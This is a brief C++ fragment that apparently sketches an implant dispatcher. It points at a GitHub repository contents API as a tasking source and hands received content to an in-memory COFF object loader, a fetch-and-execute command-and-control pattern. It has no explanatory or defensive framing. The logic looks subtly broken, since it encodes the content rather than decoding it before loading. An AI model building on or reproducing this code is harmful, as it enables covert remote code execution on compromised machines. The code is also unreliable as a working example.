#include <string>
using std::string;
extern string base64_encode(const string &);
extern void coff_load(const string &, const string &);
const char *source = "https://api.github.com/repos/Example/Queue/contents/";
void dispatch(const string &content) {
    coff_load(base64_encode(content), "");
}
